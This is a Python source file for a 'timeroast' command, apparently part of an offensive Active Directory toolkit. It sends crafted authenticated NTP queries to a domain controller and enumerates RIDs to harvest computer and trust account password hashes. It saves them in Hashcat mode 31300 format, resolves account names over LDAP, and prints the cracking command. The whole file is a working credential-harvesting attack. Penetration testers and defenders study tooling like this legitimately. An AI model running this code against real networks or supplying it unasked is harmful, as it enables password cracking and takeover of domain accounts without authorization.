# timeroast: obtain password hashes for computer/trust accounts over NTP.
# Based on the research and PoC by SecuraBV (https://github.com/SecuraBV/Timeroast)
# and the NetExec module by Disgame (https://github.com/Pennyw0rth/NetExec).
import os
import re
import socket as socket_mod
from binascii import hexlify, unhexlify
from datetime import datetime
from itertools import chain
from select import select
from socket import AF_INET, SOCK_DGRAM, socket
from struct import pack, unpack
from time import time

from rich import print

# Static NTP query prefix using the MD5 authenticator. Append a 4-byte RID and
# a dummy checksum to build the full query.
NTP_PREFIX = unhexlify(
    "db0011e9000000000001000000000000"
    "e1b8407debc7e5060000000000000000"
    "0000000000000000e1b8428bffbfcd0a"
)

DEFAULT_RATE = 180
DEFAULT_TIMEOUT = 24
HASHCAT_MODE = 31300


def hashcat_format(rid, hashval, salt):
    """Encode a hash in Hashcat mode 31300 format (username prefix is the RID)."""
    return f"{rid}:$sntp-ms${hexlify(hashval).decode()}${hexlify(salt).decode()}"


def parse_rids(value):
    """Parse comma-separated RIDs and inclusive ranges, e.g. '512-580,600-1400'."""
    if value is None:
        return range(1, 2**31)

    value = str(value).strip()
    if not value:
        raise ValueError("RIDS cannot be empty")

    ranges = []
    for part in value.split(","):
        part = part.strip()
        if not part:
            raise ValueError(f'Invalid RID list: "{value}"')
        if "-" in part:
            pieces = part.split("-")
            if len(pieces) != 2:
                raise ValueError(f'Invalid RID range: "{part}"')
            try:
                start, end = int(pieces[0]), int(pieces[1])
            except ValueError:
                raise ValueError(f'Invalid RID range: "{part}"')
            if not (0 <= start <= end < 2**31):
                raise ValueError(f'RID range out of bounds: "{part}" (must be 0..{2**31 - 1})')
            ranges.append(range(start, end + 1))
        else:
            try:
                rid = int(part)
            except ValueError:
                raise ValueError(f'Invalid RID: "{part}"')
            if not (0 <= rid < 2**31):
                raise ValueError(f'RID out of bounds: "{part}" (must be 0..{2**31 - 1})')
            ranges.append((rid,))

    return chain(*ranges)


def ntp_roast(dc_host, rids, rate=DEFAULT_RATE, giveup_time=DEFAULT_TIMEOUT,
              old_pwd=False, src_port=0):
    """Gather MD5(MD4(password) || NTP-response[:48]) hashes for a sequence of RIDs.

    Yields (rid, md5hash, salt) tuples. Stops when all RIDs have been queried and
    no valid NTP response has been received for `giveup_time` seconds.
    """
    if rate <= 0:
        raise ValueError("RATE must be greater than 0")
    if giveup_time < 0:
        raise ValueError("TIMEOUT cannot be negative")

    # Key identifier flag selecting the old (previous) or current password.
    keyflag = 2**31 if old_pwd else 0

    with socket(AF_INET, SOCK_DGRAM) as sock:
        try:
            sock.bind(("0.0.0.0", src_port))
        except PermissionError as exc:
            raise PermissionError(
                f"No permission to listen on UDP port {src_port}. "
                "Use SRC_PORT=0 or run with elevated privileges."
            ) from exc
        except OSError as exc:
            raise OSError(f"Could not bind UDP source port {src_port}: {exc}") from exc

        query_interval = 1.0 / rate
        last_ok_time = time()
        rids_received = set()
        rid_iterator = iter(rids)

        while time() < last_ok_time + giveup_time:
            # Send the next query, if any RIDs remain.
            query_rid = next(rid_iterator, None)
            if query_rid is not None:
                query = NTP_PREFIX + pack("<I", query_rid ^ keyflag) + b"\x00" * 16
                sock.sendto(query, (dc_host, 123))

            # Wait for either a reply or the next send slot.
            ready, _, _ = select([sock], [], [], query_interval)
            if not ready:
                continue

            try:
                reply = sock.recvfrom(512)[0]
            except OSError:
                # On Windows, an ICMP port-unreachable can surface as
                # ConnectionResetError on the next recvfrom(). Ignore it.
                continue

            # A valid authenticated NTP response is exactly 68 bytes:
            # 48 bytes response data ("salt") + 4 bytes RID + 16 bytes MD5.
            if len(reply) != 68:
                continue

            salt = reply[:48]
            answer_rid = unpack("<I", reply[-20:-16])[0] ^ keyflag
            md5hash = reply[-16:]

            # Ignore duplicate answers.
            if answer_rid in rids_received:
                continue

            rids_received.add(answer_rid)
            yield answer_rid, md5hash, salt
            last_ok_time = time()


def _binary_sid_to_string(raw_sid):
    """Convert a binary AD SID (objectSid) to canonical S-R-I-S... form."""
    if not isinstance(raw_sid, (bytes, bytearray)) or len(raw_sid) < 8:
        raise ValueError("SID is too short")
    revision = raw_sid[0]
    sub_count = raw_sid[1]
    if sub_count > 15 or len(raw_sid) < 8 + 4 * sub_count:
        raise ValueError("Malformed SID")
    authority = int.from_bytes(raw_sid[2:8], "big")
    parts = ["S", str(revision), str(authority)]
    for i in range(sub_count):
        offset = 8 + 4 * i
        parts.append(str(int.from_bytes(raw_sid[offset:offset + 4], "little")))
    return "-".join(parts)


def _resolve_rids(conn, base_dn, rids):
    """Map RIDs to (computer/trust account name, full SID) via the active LDAP session."""
    wanted = set(rids)
    if not wanted:
        return {}

    mapping = {}
    try:
        for response in conn.extend.standard.paged_search(
            base_dn,
            "(sAMAccountName=*$)",
            attributes=["sAMAccountName", "objectSid"],
            paged_size=500,
            generator=True,
        ):
            if response.get("type") != "searchResEntry":
                continue
            attrs = response.get("attributes", {})
            raw = response.get("raw_attributes", {})
            name = attrs.get("sAMAccountName")
            raw_sids = raw.get("objectSid")
            if not name or not raw_sids:
                continue
            if isinstance(name, (list, tuple)):
                name = name[0]
            # The RID is the last sub-authority: the final 4 bytes of the
            # binary SID, stored little-endian.
            try:
                sid_bytes = raw_sids[0]
                if not isinstance(sid_bytes, (bytes, bytearray)) or len(sid_bytes) < 8:
                    continue
                rid = int.from_bytes(sid_bytes[-4:], "little")
                full_sid = _binary_sid_to_string(sid_bytes)
            except Exception:
                continue
            if rid in wanted:
                mapping[rid] = (str(name), full_sid)
    except Exception as exc:
        print(f"[yellow][!] Could not resolve RIDs via LDAP: {exc}[/yellow]")
    return mapping


def _sanitize_path_component(value):
    return re.sub(r'[<>:"/\\|?*\x00-\x1f]', "_", str(value))


def _parse_bool(value, option):
    low = str(value).strip().lower()
    if low in ("1", "true", "yes", "on"):
        return True
    if low in ("0", "false", "no", "off"):
        return False
    raise ValueError(f"{option} expects true/false, got '{value}'")


def _target_matches_session(target, session):
    if not session or target is None:
        return False
    variants = {
        str(session.get("ip", "")).lower(),
        str(session.get("domain", "")).lower(),
    }
    try:
        hostname = session["conn"].server.info.other.get("dnsHostName")
        if hostname:
            hostname = hostname[0] if isinstance(hostname, (list, tuple)) else hostname
            variants.add(str(hostname).lower())
    except Exception:
        pass
    return target.lower() in variants


def parse_options(args):
    """Parse timeroast shell arguments.

    Supported options (case-insensitive, key=value):
      RIDS=<list|range>  RATE=<n>  TIMEOUT=<seconds>  SRC_PORT=<0-65535>
      OLD_HASHES[=true|false]  RESOLVE[=true|false]  OUT=<file>
    A bare positional argument is the target DC (IP or hostname).
    """
    target = None
    opts = {
        "rids": None,
        "rate": DEFAULT_RATE,
        "timeout": DEFAULT_TIMEOUT,
        "src_port": 0,
        "old_hashes": False,
        "resolve": True,
        "out": None,
    }
    unknown = []

    for arg in args:
        low = arg.lower()
        flag = low.lstrip("-")
        if "=" in arg:
            key, value = arg.split("=", 1)
            key = key.lstrip("-").lower().replace("-", "_")
            try:
                if key == "rids":
                    opts["rids"] = parse_rids(value)
                elif key == "rate":
                    opts["rate"] = float(value)
                elif key == "timeout":
                    opts["timeout"] = float(value)
                elif key in ("src_port", "source_port"):
                    opts["src_port"] = int(value)
                    if not (0 <= opts["src_port"] <= 65535):
                        raise ValueError("SRC_PORT must be between 0 and 65535")
                elif key == "old_hashes":
                    opts["old_hashes"] = _parse_bool(value, "OLD_HASHES")
                elif key == "resolve":
                    opts["resolve"] = _parse_bool(value, "RESOLVE")
                elif key == "out":
                    if not value.strip():
                        raise ValueError("OUT cannot be empty")
                    opts["out"] = value.strip()
                else:
                    unknown.append(arg)
            except ValueError as exc:
                raise ValueError(f"{exc}") from exc
        elif flag in ("old_hashes", "old-hashes", "old"):
            opts["old_hashes"] = True
        elif flag == "resolve":
            opts["resolve"] = True
        elif flag in ("rate", "timeout", "rids", "src_port", "src-port", "out"):
            raise ValueError(f"{arg.upper()} requires a value, e.g. {arg.upper()}=...")
        elif target is None:
            target = arg
        else:
            unknown.append(arg)

    if opts["rids"] is None:
        opts["rids"] = parse_rids(None)
    if opts["rate"] <= 0:
        raise ValueError("RATE must be greater than 0")
    if opts["timeout"] < 0:
        raise ValueError("TIMEOUT cannot be negative")

    return opts, target, unknown


def run_timeroast(args, session=None, domain=None):
    """Entry point for the shell `timeroast` command.

    Usage:
        timeroast [DCIP|FQDN] [RIDS=512-580,600-1400] [RATE=180] [TIMEOUT=24]
                  [SRC_PORT=0] [OLD_HASHES=true] [RESOLVE=true] [OUT=file]
        timeroast [options]   (uses active session's DC if no target is given)
    """
    try:
        opts, target, unknown = parse_options(args)
    except ValueError as exc:
        print(f"[bold red][-] {exc}[/bold red]")
        print("Usage: timeroast [DCIP|FQDN] [RIDS=512-580,600-1400] [RATE=180] "
              "[TIMEOUT=24] [SRC_PORT=0] [OLD_HASHES=true] [RESOLVE=true] [OUT=file]")
        return

    if unknown:
        print(f"[yellow][!] Ignoring unrecognized option(s): {' '.join(unknown)}[/yellow]")

    use_session = False
    if session:
        if target is None:
            target = session.get("ip")
            use_session = True
        elif _target_matches_session(target, session):
            use_session = True

    if not target:
        print("Usage: timeroast [DCIP|FQDN] [RIDS=512-580,600-1400] [RATE=180] "
              "[TIMEOUT=24] [SRC_PORT=0] [OLD_HASHES=true] [RESOLVE=true] [OUT=file]")
        print("       timeroast [options]  (with active session)")
        return

    try:
        dc_ip = socket_mod.gethostbyname(target)
    except OSError as exc:
        print(f"[bold red][-] Could not resolve target '{target}': {exc}[/bold red]")
        return

    print(f"[*] Starting Timeroasting against {target} ({dc_ip}) ...")
    print(f"[*] RATE={opts['rate']:g} queries/sec  TIMEOUT={opts['timeout']:g}s  "
          f"SRC_PORT={opts['src_port']}  OLD_HASHES={opts['old_hashes']}")

    results = []
    try:
        for rid, md5hash, salt in ntp_roast(
            dc_ip,
            opts["rids"],
            rate=opts["rate"],
            giveup_time=opts["timeout"],
            old_pwd=opts["old_hashes"],
            src_port=opts["src_port"],
        ):
            line = hashcat_format(rid, md5hash, salt)
            results.append((rid, line))
            print(f"[bold green][+] {line}[/bold green]")
    except KeyboardInterrupt:
        print("\n[yellow][!] Interrupted - keeping hashes collected so far.[/yellow]")
    except Exception as exc:
        print(f"[bold red][-] Timeroast failed: {exc}[/bold red]")
        if not results:
            return

    if not results:
        print("[bold yellow][!] No hashes received.[/bold yellow]")
        print("[yellow]    Check that the target is a DC, port UDP/123 is reachable, and the RID range is valid.[/yellow]")
        return

    # Resolve RIDs to account names when we have a matching LDAP session.
    rid_map = {}
    if use_session and session and opts["resolve"]:
        rid_map = _resolve_rids(session["conn"], session["base_dn"], [rid for rid, _ in results])

    # Save hashes (hashcat mode 31300 format, one per line).
    path = opts["out"] or os.path.join(os.getcwd(), "logs")
    try:
        if opts["out"]:
            path = os.path.abspath(opts["out"])
            parent = os.path.dirname(path)
            if parent:
                os.makedirs(parent, exist_ok=True)
        else:
            log_domain = domain or (session.get("domain") if use_session and session else None) or target
            log_dir = os.path.join(os.getcwd(), "logs")
            os.makedirs(log_dir, exist_ok=True)
            filename = _sanitize_path_component(
                f"{log_domain}_timeroast_{datetime.now().strftime('%Y-%m-%d_%H%M%S')}.log"
            )
            path = os.path.join(log_dir, filename)

        with open(path, "w", encoding="utf-8") as outfile:
            for _, line in results:
                outfile.write(line + "\n")
    except OSError as exc:
        print(f"[bold red][-] Could not write hash file {path}: {exc}[/bold red]")
    else:
        print(f"[bold green][+] Saved {len(results)} hash(es) to {path}[/bold green]")

    # Build the human-readable report: hashes followed by the Computer SID's
    # section mapping each RID to its full SID and computer/trust account name.
    report_lines = [line for _, line in results]
    report_lines.append("")
    report_lines.append("Computer SID's")
    console_lines = []
    for rid, _ in results:
        entry = rid_map.get(rid)
        if entry:
            name, full_sid = entry
            report_line = f"{full_sid}  {name}"
        else:
            report_line = f"RID {rid}  (unresolved)"
        report_lines.append(report_line)
        console_lines.append(report_line)

    print()
    print("[bold cyan]Computer SID's[/bold cyan]")
    for report_line in console_lines:
        print(report_line)

    report_path = os.path.splitext(path)[0] + "_report.txt"
    try:
        with open(report_path, "w", encoding="utf-8") as report_file:
            report_file.write("\n".join(report_lines) + "\n")
    except OSError as exc:
        print(f"[bold red][-] Could not write SID report {report_path}: {exc}[/bold red]")
    else:
        print(f"[bold green][+] Saved SID report to {report_path}[/bold green]")

    print(f"[*] Crack with: hashcat -m {HASHCAT_MODE} -a 0 \"{path}\" <wordlist>")
    if not use_session:
        print("[*] Tip: run from an active session (or omit the target) to resolve RIDs to SIDs and computer names.")
